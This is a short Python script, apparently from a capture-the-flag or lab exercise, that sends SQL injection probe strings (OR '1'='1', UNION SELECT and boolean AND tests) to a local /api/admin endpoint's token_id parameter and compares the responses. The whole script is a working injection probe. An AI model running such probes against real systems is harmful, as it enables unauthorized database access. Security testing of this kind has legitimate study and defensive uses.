import urllib.request

base = "http://127.0.0.1:26785"

# Compare responses with different token_ids
tests = [
    "1",
    "1' OR '1'='1",
    "1' OR 1=1--",
    "' OR '1'='1",
    "admin",
    "flag",
    "secret",
    "UNION SELECT 1",
    "1' UNION SELECT 1--",
    "' UNION SELECT 1--",
    "1' UNION SELECT 'test'--",
    "1' AND 1=1--",
    "1' AND 1=2--",
]

for t in tests:
    from urllib.parse import quote
    url = f"{base}/api/admin?token_id={quote(t)}"
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        ct = req.headers.get('Content-Type', '')
        print(f"[{t[:40]:40s}] CT={ct:20s} len={len(body):4d} first={body[:80]!r}")
    except Exception as e:
        print(f"[{t[:40]:40s}] ERROR: {e}")

